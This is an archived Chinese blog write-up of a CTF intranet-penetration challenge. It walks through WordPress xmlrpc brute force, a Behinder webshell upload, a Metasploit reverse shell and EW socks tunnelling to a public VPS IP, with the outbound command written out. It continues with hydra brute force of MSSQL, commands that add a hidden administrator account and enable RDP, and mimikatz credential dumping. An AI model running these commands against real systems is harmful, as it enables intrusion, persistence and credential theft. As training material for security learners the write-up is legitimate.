---
title: CTF内网渗透题
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/ctfneiwang
published_at: '2020-10-15'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
summary: 记一次CTF内网渗透，据说是从护网复现过来的。 这是第一个flag。。。 既然我们知道这是wordpress正常套路那我们通过wpscan扫描一下 如下图发现存在xmlrpc.php，根据经验这个php存在用户密码爆破，那我们尝试一下
  参考：Wordpress xmlrpc.php -common vulnerabil...
license: 版权归原作者所有
content_hash: sha256:436d9d8d381e1ccf37ae0be2c3b1fe809a3affd4fcc95e6fd0dbd9c992405a33
---

> **原文标题**：CTF内网渗透题
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/ctfneiwang>
> **发布日期**：2020-10-15 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 记一次CTF内网渗透，据说是从护网复现过来的。

`这是第一个flag。。。`
[![a.md.png](./images/01.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/XYVLCT.png)
既然我们知道这是wordpress正常套路那我们通过`wpscan`扫描一下

---

如下图发现存在xmlrpc.php，根据经验这个php存在用户密码爆破，那我们尝试一下
参考：[Wordpress xmlrpc.php -common vulnerabilites & how to exploit them](https://medium.com/@the.bilal.rizwan/wordpress-xmlrpc-php-common-vulnerabilites-how-to-exploit-them-d8d3c8600b32)
[![QQ20191012000758.png](./images/02.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/YygAkD.png)

通过文章发布的地方知道存在一个power_admin的用户
[![SWYT13G1LF0YTM8V3M9A.png](./images/03.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/4jKvvY.png)
通过`xmlrpc.php`验证一下
[![HFT3U203JYN_0GXU0X7.md.png](./images/04.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/ZpUhR0.png)
不知道为什么是不是我个人问题输入正确账号密码后没有直接给我跳转到wp-admin/index.php页面还是在原来页面。我只能通过替换cookie后直接访问。
[![NC85I4XP14RYQZOMYHK.md.png](./images/05.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/hwSKJa.png)
在媒体库内直接上传冰蝎一句话后访问正常操作
[![9219XMTIHPMKF937Y.png](./images/06.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/olvWei.png)
之后通过冰蝎配合msf反弹shell
[![1E42VR__1LT_7UMYS6E.png](./images/07.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/Tn6BvB.png)

内网穿透我比较常用的手法是通过ew配合proxychains
[如何通过EW做Socks5代理进行内网渗透 - 知乎](https://zhuanlan.zhihu.com/p/32822159)
ew for linux下载地址：[ew](http://118.126.66.150/ew_for_linux64)

---

首先在公网的vps上通过ew监听1080和1024
`./ew_for_linux64 -s rcsocks -l 1080 -e 1024 &`
之后通过msf把ew客户端上传到靶机上

```
meterpreter > upload /root/ew/ew_for_linux64 /tmp/
[*] uploading  : /root/ew/ew_for_linux64 -> /tmp/
[*] uploaded   : /root/ew/ew_for_linux64 -> /tmp//ew_for_linux64
meterpreter >
meterpreter > shell
Process 20657 created.
Channel 0 created.
cd /tmp
chmod 777 ew_for_linux64
./ew_for_linux64 -s rssocks -d 118.126.66.150 -e 1024
```

在配置一下本地kali的proxychains
编辑`/etc/proxychains.conf`,在最下面一行修改为公网vps的地址和端口
[![K5Y013PSU5M83UBVBXPV.png](./images/08.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/T1FNkx.png)
正确配置后就可愉快的探索内网了，如下图通过`proxychains nmap -sT 192.168.1.2 -Pn`扫描1.2主机的端口，这里我就不扫描内网了可以通过msf的模块扫描，我这里直接通过webshell尝试ping邻居的IP来获取主机（注意icmp协议是无法通过proxychains传递的）。
[![3ZNZLFWSSM47GFEU2O.png](./images/09.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/5wFub4.png)
发现存在1433端口通过hydra爆破密码，我前面已经爆破过了所以知道密码是123456演示一下，hydra命令我就不解释了看下help文档就会了。
[![0W970XQWF9T7WQWXJGN2E.md.png](./images/10.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/GJuZ6d.png)
通过`proxychains msfconsole`使用`use auxiliary/admin/mssql/mssql_exec`模块执行命令
[![QQ20191012010458.png](./images/11.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/KMudsD.png)
添加账户设置管理员，开启3389

```
net user 1111 abc.123 /add
net localgroup administrators 1111 /add
REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

[![NY5_FWI1V_B79CBEDMU.png](./images/12.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/hZFi47.png)
现在可以通过rdesktop直接访问
[![HTE8Q1ILEEY59JQ0_V2.png](./images/13.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/Bb1WIQ.png)
上传神奇mimikz！！获取管理员密码

```
privilege::debug
sekurlsa::logonpasswords
```

[![BKJXCL2EW5SSLEMFR.png](./images/14.webp)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/eb6d61.png)

[![YWY4ZGBZMJEAMOVV7O.png](./images/15.png)](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/3xtF0N.png)

还有一台主机通过密码flag3{xxxx}账号administrator直接远程桌面连接即可
